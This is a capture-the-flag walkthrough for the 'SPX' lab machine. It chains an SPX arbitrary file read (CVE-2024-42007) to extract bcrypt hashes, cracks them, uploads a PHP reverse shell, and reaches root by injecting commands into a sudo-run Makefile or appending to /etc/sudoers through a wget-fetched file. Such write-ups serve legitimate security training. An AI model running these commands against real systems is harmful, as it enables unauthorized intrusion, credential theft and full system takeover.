# SPX

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.236.186
```

Open ports discovered:

- **22** — SSH (filtered)
- **80** — HTTP (filtered)
  - Additional pages found:
    - `http://192.168.236.108/phpinfo.php`

Ran `nmap` with service version detection and TCP connect scan to confirm open ports:

```
nmap -sVC -p- -v -T4 -sT --open 192.168.236.108
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 b9:bc:8f:01:3f:85:5d:f9:5c:d9:fb:b6:15:a0:1e:74 (ECDSA)
|_  256 53:d9:7f:3d:22:8a:fd:57:98:fe:6b:1a:4c:ac:79:67 (ED25519)
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-title: Tiny File Manager
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Key findings from the nmap scan:

- Port **22** — SSH (OpenSSH 8.9p1 Ubuntu 3ubuntu0.10)
- Port **80** — HTTP (Apache httpd 2.4.52)

Browsed to `http://192.168.236.108` — a Tiny File Manager login page. Attempted login with default credentials (`admin:admin@123` and `user:12345`), but both failed.

Searched ExploitDB for Tiny File Manager vulnerabilities:

```
searchsploit tiny file manager
----------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                     |  Path
----------------------------------------------------------------------------------- ---------------------------------
Manx 1.0.1 - '/admin/tiny_mce/plugins/ajaxfilemanager/ajax_get_file_listing.php' M | php/webapps/36364.txt
Manx 1.0.1 - '/admin/tiny_mce/plugins/ajaxfilemanager_OLD/ajax_get_file_listing.ph | php/webapps/36365.txt
MCFileManager Plugin for TinyMCE 3.2.2.3 - Arbitrary File Upload                   | php/webapps/15768.txt
Tiny File Manager 2.4.6 - Remote Code Execution (RCE)                              | php/webapps/50828.sh
TinyMCE MCFileManager 2.1.2 - Arbitrary File Upload                                | php/webapps/15194.txt
----------------------------------------------------------------------------------- ---------------------------------
```

Version 2.4.6 was identified as vulnerable to remote code execution.

Downloaded the RCE script and reviewed its usage:

```
searchsploit -m 50828

cat 50828.sh
...
$0 <URL> <Admin Username> <Password>

Example: $0 http://files.ubuntu.local/index.php admin \"admin@123\"
```

The exploit requires authentication, but no credentials were available at this point.

Browsed to `http://192.168.236.108/phpinfo.php` — SPX support was found to be enabled (version 0.4.15).

Searched online for SPX vulnerabilities and found that it is vulnerable to **CVE-2024-42007** (Arbitrary File Read). A proof-of-concept script was located at: https://raw.githubusercontent.com/Strikoder-Premium/CVE-2024-42007-POC/refs/heads/main/CVE_2024_42007.py

Ran the arbitrary file read exploit to retrieve `/etc/passwd`:

```
python3 CVE_2024_42007.py -t http://192.168.236.108/ -f /etc/passwd -k a2a90ca2f9f0ea04d267b16fb8e63800
[*] Target: http://192.168.236.108/
[*] File: /etc/passwd
[*] SPX_KEY: a2a90ca2f9f0ea04d267b16fb8e63800

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:102:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:104::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:104:105:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
pollinate:x:105:1::/var/cache/pollinate:/bin/false
sshd:x:106:65534::/run/sshd:/usr/sbin/nologin
syslog:x:107:113::/home/syslog:/usr/sbin/nologin
uuidd:x:108:114::/run/uuidd:/usr/sbin/nologin
tcpdump:x:109:115::/nonexistent:/usr/sbin/nologin
tss:x:110:116:TPM software stack,,,:/var/lib/tpm:/bin/false
landscape:x:111:117::/var/lib/landscape:/usr/sbin/nologin
usbmux:x:112:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin
lxd:x:999:100::/var/snap/lxd/common/lxd:/bin/false
fwupd-refresh:x:113:118:fwupd-refresh user,,,:/run/systemd:/usr/sbin/nologin
profiler:x:1000:1000::/home/profiler:/bin/bash
```

A `profiler` user was identified with a home directory at `/home/profiler`.

Searched online for the location where Tiny File Manager stores credentials. Found that in Tiny File Manager, `index.php` is the main config file and contains the `$auth_users` array with bcrypt password hashes (Credit: [Tiny File Manager Guide](https://x7331.gitbook.io/boxes/tl-dr/web/applications/tiny-file-manager)).

Ran the arbitrary file read exploit to retrieve `/var/www/html/index.php`:

```
python3 CVE_2024_42007.py -t http://192.168.236.108/ -f /var/www/html/index.php -k a2a90ca2f9f0ea04d267b16fb8e63800
...
/**
 * H3K | Tiny File Manager V2.5.3
 * @author CCP Programmers
 * @github https://github.com/prasathmani/tinyfilemanager
 * @link https://tinyfilemanager.github.io
 */
...
// Login user name and password
// Users: array('Username' => 'Password', 'Username2' => 'Password2', ...)
// Generate secure password hash - https://tinyfilemanager.github.io/docs/pwd.html
$auth_users = array(
    'admin' => '$2y$10$7LaMUa8an8NrvnQsj5xZ3eDdOejgLyXE8IIvsC.hFy1dg7rPb9cqG',
    'user' => '$2y$10$x8PS6i0Sji2Pglyz7SLFruYFpAsz9XAYsdiPyfse6QDkB/QsdShxi'
);
```

Key findings:

- Tiny File Manager version is 2.5.3, which is not vulnerable to the RCE exploit (50828) previously identified.
- Two bcrypt password hashes were extracted:
  - `admin:$2y$10$7LaMUa8an8NrvnQsj5xZ3eDdOejgLyXE8IIvsC.hFy1dg7rPb9cqG`
  - `user:$2y$10$x8PS6i0Sji2Pglyz7SLFruYFpAsz9XAYsdiPyfse6QDkB/QsdShxi`

Saved the hashes to a file and performed password hash cracking:

```
nano hash.txt
$2y$10$7LaMUa8an8NrvnQsj5xZ3eDdOejgLyXE8IIvsC.hFy1dg7rPb9cqG
$2y$10$x8PS6i0Sji2Pglyz7SLFruYFpAsz9XAYsdiPyfse6QDkB/QsdShxi

hashcat --identify hash.txt
The following 6 hash-modes match the structure of your input hash:

    | Name                                                | Category
=====+====================================================+======================================
25600 | bcrypt(md5($pass))                                  | Generic KDF
25800 | bcrypt(sha1($pass))                                 | Generic KDF
30600 | bcrypt(sha256($pass))                               | Generic KDF
28400 | bcrypt(sha512($pass))                               | Generic KDF
 3200 | bcrypt $2*$, Blowfish (Unix)                        | Operating System
33800 | WBB4 (Woltlab Burning Board) [bcrypt(bcrypt($pass))]| Forums, CMS, E-Commerce

hashcat -m 3200 hash.txt /usr/share/wordlists/rockyou.txt
...
$2y$10$x8PS6i0Sji2Pglyz7SLFruYFpAsz9XAYsdiPyfse6QDkB/QsdShxi:profiler
$2y$10$7LaMUa8an8NrvnQsj5xZ3eDdOejgLyXE8IIvsC.hFy1dg7rPb9cqG:lowprofile
```

Retrieved credentials (took approximately 1.5 hours to crack):

- `admin:lowprofile`
- `user:profiler`

Logged into the admin account at `http://192.168.236.108` and uploaded a PHP reverse shell at `http://192.168.236.108/index.php?p=&upload`.

Browsed to `http://192.168.236.108/reverse_shell.php` and caught the reverse shell with `penelope` as `www-data`:

```
www-data@spx:/$ whoami
www-data
```

Attempted to find `local.txt` but could not be found:

```
www-data@spx:/var/www/plan.bitforge.lab/public_html/www/upload/files/hrxk28$ find / -name local.txt 2>/dev/null
```

The file appeared to be in another user's directory with restricted permissions. Since we have some passwords we could try, attempted login via `su`.

Logged in as `profiler`:

```
www-data@spx:/$ su profiler
Password: lowprofile
```

Password reuse was confirmed.

Retrieved the `local.txt` flag:

```
profiler@spx:~$ cd ~
profiler@spx:~$ cat local.txt
c5e7fd08bfc88a025ca2c86b09e301d4
```

## Privilege escalation

Checked sudo privileges:

```
profiler@spx:~/php-spx$ sudo -l
...
User profiler may run the following commands on spx:
    (ALL) /usr/bin/make install -C /home/profiler/php-spx
```

The `profiler` user can run `/usr/bin/make install` as root within `/home/profiler/php-spx`. This presents an opportunity to manipulate the Makefile for privilege escalation.

Modified the Makefile in `/home/profiler/php-spx/`:

```
profiler@spx:~$ cd php-spx/
profiler@spx:~/php-spx$ nano Makefile
...
install: $(all_targets) $(install_targets)
	bash
```

Added `bash` as an additional recipe line under the existing `install` target, then executed it with sudo to gain a root shell:

```
profiler@spx:~/php-spx$ sudo /usr/bin/make install -C /home/profiler/php-spx
make: Entering directory '/home/profiler/php-spx'
/bin/sh /root/php-spx/libtool --mode=install cp ./spx.la /root/php-spx/modules
libtool: install: cp ./.libs/spx.so /root/php-spx/modules/spx.so
libtool: install: cp ./.libs/spx.lai /root/php-spx/modules/spx.la
libtool: finish: PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin:/sbin" ldconfig -n /root/php-spx/modules
...
Installing shared extensions:     /usr/lib/php/20210902/
Installing SPX web UI to: /usr/share/misc/php-spx/assets/web-ui
bash
root@spx:/home/profiler/php-spx# whoami
root
```

Retrieved the `proof.txt` flag:

```
root@spx:/home/profiler/php-spx# cd /root
root@spx:~# cat proof.txt
7b11bc3b32f4339944602c62872e0369
```

### Alternative Privilege Escalation — Makefile sudoers modification

An alternative privilege escalation method uses the same `sudo make` misconfiguration but modifies the Makefile to append the `profiler` user to `/etc/sudoers` with full NOPASSWD privileges instead of spawning a direct bash shell.

Create a Makefile on the attacking machine with the following content (note: tabs must be used, not spaces):

```
install:
    echo "profiler ALL=(root) NOPASSWD: ALL" >> /etc/sudoers
```

Transfer the Makefile to the target (e.g., via a simple HTTP server) and replace the original:

```
profiler@spx:~/php-spx$ wget http://<attacker-ip>/Makefile -O /home/profiler/php-spx/Makefile
```

Run the sudo command to trigger the Makefile, then switch to root:

```
profiler@spx:~/php-spx$ sudo /usr/bin/make install -C /home/profiler/php-spx
profiler@spx:~/php-spx$ sudo -i
root@spx:~# whoami
root
```

Credit: [Lepton — PG Practice SPX (Linux)](https://medium.com/@dumbangrydog/pg-practice-spx-linux-5f28e23c8ee0)
